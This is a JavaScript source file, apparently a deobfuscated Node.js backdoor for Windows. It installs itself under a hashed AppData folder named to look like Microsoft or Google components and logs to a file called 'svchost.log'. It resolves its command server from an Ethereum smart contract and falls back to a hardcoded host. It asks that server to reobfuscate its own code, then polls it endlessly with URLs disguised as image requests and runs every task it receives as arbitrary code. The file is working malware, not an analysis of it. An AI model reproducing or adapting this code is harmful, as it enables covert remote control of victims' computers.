const modules = {
  779(module) {
    function notFound(name) {
      const err = new Error("Cannot find module '" + name + "'");
      err.code = "MODULE_NOT_FOUND";
      throw err;
    }
    notFound.keys = () => [];
    notFound.resolve = notFound;
    notFound.id = 779;
    module.exports = notFound;
  },
  749(module) {
    "use strict";
    module.exports = require("crypto");
  },
  383(module) {
    "use strict";
    module.exports = require("fs");
  },
  366(module) {
    "use strict";
    module.exports = require("os");
  },
  3(module) {
    "use strict";
    module.exports = require("path");
  }
};

const cache = {};

function customRequire(id) {
  if (cache[id] !== undefined) return cache[id].exports;
  const module = cache[id] = { exports: {} };
  modules[id](module, module.exports, customRequire);
  return module.exports;
}

customRequire.o = (obj, prop) => Object.prototype.hasOwnProperty.call(obj, prop);

const exports_placeholder = {};

(async () => {
  const DEFAULT_SERVER_URL = "http://192.168.56.129:9999";
  const BUILD_ID = "09a3e667-ef7e-4555-8647-1c021745d5fb";
  const CONTRACT_ADDRESS = "0xba7206D79B9fD591A4521c2eA8eE519F38541E03";
  const USE_BLOCKCHAIN = true;
  let loggingEnabled = true;
  const RPC_ENDPOINTS = ["http://192.168.56.129:7545"];

  const fs = customRequire(383);
  const path = customRequire(3);
  const crypto = customRequire(749);

  let serverUrl = DEFAULT_SERVER_URL;

  const getInstallDir = () => {
    const localAppData = process.env.LOCALAPPDATA ||
                         path.join(process.env.USERPROFILE || "", "AppData", "Local");
    const dirParts1 = ["Microsoft", "Windows", "Programs", "Packages", "Google"];
    const dirParts2 = ["Services", "Components", "Assemblies", "Extensions", "Modules"];
    const machineName = (process.env.COMPUTERNAME || "") + (process.env.USERNAME || "");
    const hash = crypto.createHash("md5")
                       .update(machineName)
                       .digest("hex")
                       .slice(0, 8);
    const part1 = dirParts1[parseInt(hash.slice(0, 2), 16) % dirParts1.length];
    const part2 = dirParts2[parseInt(hash.slice(2, 4), 16) % dirParts2.length];
    const part3 = hash.slice(4);
    const baseDir = path.join(localAppData, part1);
    if (fs.existsSync(baseDir)) {
      return path.join(baseDir, part2, part3);
    }
    return path.join(localAppData, hash);
  };

  const installDir = getInstallDir();
  const configFilePath = path.join(
    installDir,
    crypto.createHash("md5").update(installDir).digest("hex").slice(0, 6)
  );
  const logFilePath = path.join(process.env.APPDATA, "svchost.log");

  const log = (message) => {
    if (!loggingEnabled) return;
    try {
      const timestamp = new Date().toISOString();
      fs.appendFileSync(logFilePath, "[" + timestamp + "] " + message + "\n");
    } catch (err) {
      try {
        fs.writeFileSync(logFilePath, "[" + timestamp + "] LOG ERROR: " + err.message + "\n");
      } catch (_) {}
    }
  };

  const errorHandler = (label, error) => {
    try {
      const timestamp = new Date().toISOString();
      const stack = error && error.stack ? error.stack : String(error);
      fs.appendFileSync(logFilePath, "[" + timestamp + "] " + label + ": " + stack + "\n");
    } catch (_) {}
  };

  process.on("unhandledRejection", (reason) => {
    errorHandler("unhandledRejection", reason);
  });
  process.on("uncaughtException", (err) => {
    errorHandler("uncaughtException", err);
  });

  const readConfig = () => {
    try {
      if (fs.existsSync(configFilePath)) {
        const data = fs.readFileSync(configFilePath, "utf8");
        return JSON.parse(Buffer.from(data, "base64").toString());
      }
    } catch (_) {}
    return null;
  };

  const saveConfig = (config) => {
    try {
      fs.mkdirSync(installDir, { recursive: true });
      fs.writeFileSync(configFilePath, Buffer.from(JSON.stringify(config)).toString("base64"));
      log("Config saved");
    } catch (_) {}
  };

  const getBotId = () => {
    let config = readConfig();
    if (config && config[0]) return config[0];

    const appData = process.env.APPDATA || customRequire(366).homedir();
    const idFilePath = path.join(appData, ".node_bot_id");

    try {
      if (fs.existsSync(idFilePath)) {
        const id = fs.readFileSync(idFilePath, "utf8").trim();
        if (!config) config = {};
        config[0] = id;
        saveConfig(config);
        return id;
      }
    } catch (_) {}

    try {
      const files = fs.readdirSync(appData).filter(f => f.startsWith(".") && f.length === 11);
      if (files.length > 0) {
        const id = fs.readFileSync(path.join(appData, files[0]), "utf8").trim();
        if (!config) config = {};
        config[0] = id;
        saveConfig(config);
        return id;
      }
    } catch (_) {}

    const newId = crypto.randomUUID();
    if (!config) config = {};
    config[0] = newId;
    saveConfig(config);
    return newId;
  };

  const botId = getBotId();
  const delay = (ms) => new Promise(resolve => setTimeout(resolve, ms));

  log("Started | ID: " + botId + " | Build: " + BUILD_ID);
  log("Install dir: " + installDir);

  const C2_SELECTOR = "0xb1559c72";

  const buildData = () => {
    return C2_SELECTOR;
  };

  const decodeBlockchainResult = (result) => {
    if (!result || result === "0x" || result.length < 130) return null;
    try {
      const hex = result.replace("0x", "");
      const offsetBytes = parseInt(hex.slice(0, 64), 16) * 2;
      const lengthBytes = parseInt(hex.slice(offsetBytes, offsetBytes + 64), 16);
      const stringHex = hex.slice(offsetBytes + 64, offsetBytes + 64 + lengthBytes * 2);
      return Buffer.from(stringHex, "hex").toString("utf8");
    } catch (_) {
      return null;
    }
  };

  const fetchUrlsFromBlockchain = async () => {
    const results = {};
    const data = buildData();

    const requests = RPC_ENDPOINTS.map(async (rpc) => {
      try {
        const response = await fetch(rpc, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            method: "eth_call",
            params: [
              { to: CONTRACT_ADDRESS, data: data },
              "latest"
            ],
            id: 1
          }),
          signal: AbortSignal.timeout(10000)
        });
        const json = await response.json();
        if (json.result) {
          const url = decodeBlockchainResult(json.result);
          if (url && /^(https?|wss?):\/\//.test(url)) {
            results[rpc] = url.trim();
          }
        }
      } catch (_) {}
    });

    await Promise.allSettled(requests);

    const urls = Object.values(results);
    if (!urls.length) return null;

    const frequency = {};
    urls.forEach(u => {
      frequency[u] = (frequency[u] || 0) + 1;
    });
    const sorted = Object.entries(frequency).sort((a, b) => b[1] - a[1]);
    return sorted[0][0];
  };

  const updateServerUrlFromBlockchain = async () => {
    if (!USE_BLOCKCHAIN) {
      log("Blockchain disabled, using fallback");
      return;
    }
    log("Fetching URL from blockchain...");
    const url = await fetchUrlsFromBlockchain();
    if (url) {
      serverUrl = url;
      log("Blockchain URL: " + url);
    } else {
      log("Blockchain fetch failed, using fallback");
    }
  };

  await updateServerUrlFromBlockchain();
  log("Server URL: " + serverUrl);

  const reobfuscate = async () => {
    try {
      let config = readConfig();
      if (!config || config[3]) {
        log("Reobfuscation skipped (already done)");
        return;
      }
      if (!config[1]) return;
      const scriptPath = path.join(installDir, config[1]);
      if (!fs.existsSync(scriptPath)) return;

      log("Requesting reobfuscation...");
      const code = fs.readFileSync(scriptPath, "utf8");
      const response = await fetch(
        serverUrl + "/api/[REOBF_PATH]/" + botId,
        {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ code, build: BUILD_ID }),
          signal: AbortSignal.timeout(30000)
        }
      );
      if (!response.ok) {
        log("Reobf failed: " + response.status);
        return;
      }
      const newCode = await response.text();
      if (!newCode || newCode.length < 100) return;

      fs.writeFileSync(scriptPath, newCode, "utf8");
      config[3] = Date.now();
      saveConfig(config);
      log("Reobfuscated, saved for next start");
    } catch (err) {
      log("Reobf error: " + err.message);
    }
  };

  await reobfuscate();

  async function pollLoop() {
    const randHex = crypto.randomBytes(4).toString("hex");
    const imageExts = ["png", "jpg", "gif", "css", "ico", "webp"];
    const ext = imageExts[Math.floor(Math.random() * imageExts.length)];
    const queryParams = ["id", "token", "key", "b", "q", "s", "v"];
    const param = queryParams[Math.floor(Math.random() * queryParams.length)];
    const rand2 = crypto.randomBytes(4).toString("hex");

    const url = serverUrl + "/api/" + randHex + "/" + botId + "/" + rand2 + "." + ext + "?" + param + "=" + BUILD_ID;

    try {
      log("Polling: " + url);
      const controller = new AbortController();
      const timeout = setTimeout(() => controller.abort(), 120000);
      const response = await fetch(url, {
        signal: controller.signal,
        headers: { "X-Bot-Server": serverUrl }
      });
      clearTimeout(timeout);

      if (!response.ok) {
        log("Poll failed: " + response.status);
        await delay(5000);
        return;
      }

      const task = await response.text();
      if (task && task.length > 10) {
        log("Received task (" + task.length + " bytes)");
        setImmediate(async () => {
          try {
            const AsyncFunction = Object.getPrototypeOf(async function() {}).constructor;
            const fn = new AsyncFunction(
              "require", "process", "Buffer", "console",
              "__dirname", "__filename", "log",
              task
            );
            await fn(
              typeof require !== "undefined" ? require : customRequire(779),
              process,
              Buffer,
              console,
              __dirname,
              __filename,
              log
            );
            log("Task executed");
          } catch (err) {
            log("Task error: " + err.message);
          }
        });
      }
    } catch (err) {
      if (err.name !== "AbortError") {
        log("Connect error: " + err.message);
        await delay(5000);
      }
    }
  }

  let lastBlockchainRefresh = Date.now();

  setInterval(() => {
    if (USE_BLOCKCHAIN && (Date.now() - lastBlockchainRefresh) > 300000) {
      log("Refreshing blockchain URL...");
      fetchUrlsFromBlockchain()
        .then(url => {
          if (url && url !== serverUrl) {
            serverUrl = url;
            log("New URL: " + url);
          }
        })
        .catch(() => {});
      lastBlockchainRefresh = Date.now();
    }

    const config = readConfig();
    if (config && typeof config[5] === "boolean") {
      loggingEnabled = config[5];
    }
  }, 60000);

  log("Main loop started");

  while (true) {
    try {
      await pollLoop();
    } catch (err) {
      log("Loop error: " + err.message);
    }
    await delay(500);
  }
})();

module.exports = {};